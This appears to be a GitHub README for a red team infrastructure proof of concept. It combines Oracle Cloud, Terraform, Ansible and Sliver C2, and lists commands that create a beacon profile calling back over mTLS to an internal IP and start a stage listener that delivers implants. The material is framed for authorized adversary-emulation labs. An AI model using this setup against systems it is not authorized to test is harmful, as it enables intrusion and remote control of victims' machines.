
# StageForge

<img width="1774" height="887" alt="StageForge_Black" src="https://github.com/user-attachments/assets/924977a9-3744-4c0a-888c-6de141cfcb31" />


## Overview
StageForge is an Infrastructure-as-Code (IaC) proof of concept for cloud-based red team infrastructure research. It combines Oracle Cloud Infrastructure (OCI), Terraform, Ansible, and Sliver to explore repeatable infrastructure provisioning, configuration management, and staged implant delivery in authorized adversary-emulation laboratories.

## Purpose
StageForge explores the intersection of offensive security engineering, cloud engineering, and DevSecOps. Its objectives are to:
- Establish reproducible cloud-based security research environments.
- Reduce manual infrastructure provisioning and configuration effort.
- Study staged delivery as a distinct concept from beacon-based communications.
- Evaluate infrastructure configuration, security telemetry, and lifecycle management.
- Provide a foundation for controlled experiments and future infrastructure validation research.


<img width="1274" height="2016" alt="Drawing 2025-07-25 23 03 02 excalidraw" src="https://github.com/user-attachments/assets/fa60a0f6-f777-4a76-98a3-bde1783037e1" />


## Requirements
- [OCI Account](https://signup.oraclecloud.com/)
- [Sliver C2 Installed](https://sliver.sh/tutorials)
- [Install Terraform](https://developer.hashicorp.com/terraform/tutorials/aws-get-started/install-cli)
- [Install Ansible](https://docs.ansible.com/ansible/latest/installation_guide/intro_installation.html)
- SSH Key Pair:
  
Generate SSH keypair to access the OCI compute instances and resources:
```go
ssh-keygen -t RSA -b 4096 -f ~/.ssh/oci_key
```


### Default Login

Once the OCI instance has been fully deployed and provisioned, attempt to SSH into it with the default username: `opc`, like so:
```go
ssh -i ~/.ssh/oci_key opc@COMPUTE_INSTANCE_IP
```

## Ansible things to Note

### Tips
- Install [`prettier`](https://prettier.io/) to auto format your Ansible playbooks. This will ensure your playbooks are syntatically correct and save you a TON of headaches!
-  DigitalOcean has a thorough Ansible tutorial series that with some helpful commands that can assist you in trouble shooting, configuration management etc:  [How To Manage Remote Servers with Ansible](https://www.digitalocean.com/community/tutorial-series/how-to-manage-remote-servers-with-ansible)

Ansible 2.18 is not compatible with this Oracle 8 Linux Python version, will have to downgrade Ansible
```go
pipx install ansible-core==2.16.8
```

Ensure the Ansible tools are available in your `$PATH`
```go
pipx ensurepath
```


Test Ansible playbook
```go
ansible-playbook get_stager.yml --ask-become-pass
```


## Execution Workflow

### 1) Sliver C2

**1) Create the profile**

The following command creates a new profile that we will use for our stage listener. When the stager is executed on the target it will call back to the stage listener and will form the beacon based on the below profile:   
```go
profiles new --mtls 10.40.66.242 --arch arm64 --os linux --format elf anxiety-prone-gator
```
List the profile(s) you just created
```go
profiles
```

Start the mtls listener to catch the eventual connection request from the implant
```go
mtls
```

List the jobs:
```go
jobs
```

**2) Stage Listener.**

Create stager listener and map to the profile `anxiety-prone-gator`. Once it receives the request from the stager/payload, it will send the beacon through that connection. The stage listener knows which beacon to send because it is attached to the beacon profile [[#profiles command]]. The below will generate a random name for the stager. Grab that stager from the target machine.
```go
stage-listener --url http://10.40.66.242:5555 --profile anxiety-prone-gator
```

### Terraform Deployment Instructions

1. Clone the repository and change into the directory

```go
git clone https://github.com/datboyblu3/StageForge

cd StageForge
```

2. Initialize Terraform to configure the OCI provider
```go
terraform init
```

3. Create the Terraform deployment plan. This will display what changes will be made
```go
terraform plan
```

4. Apply the plan to deploy your OCI infrastructure
```go
terraform apply --auto-approve
```

## Troubleshooting Tips

### Troubleshooting Terraform

### Troubleshooting Ansible

### Troubleshooting OCI

### Troubleshooting Sliver



---
**Disclaimer:** This project is for educational and research purposes only. Unauthorized use in production or external environments is strictly prohibited.
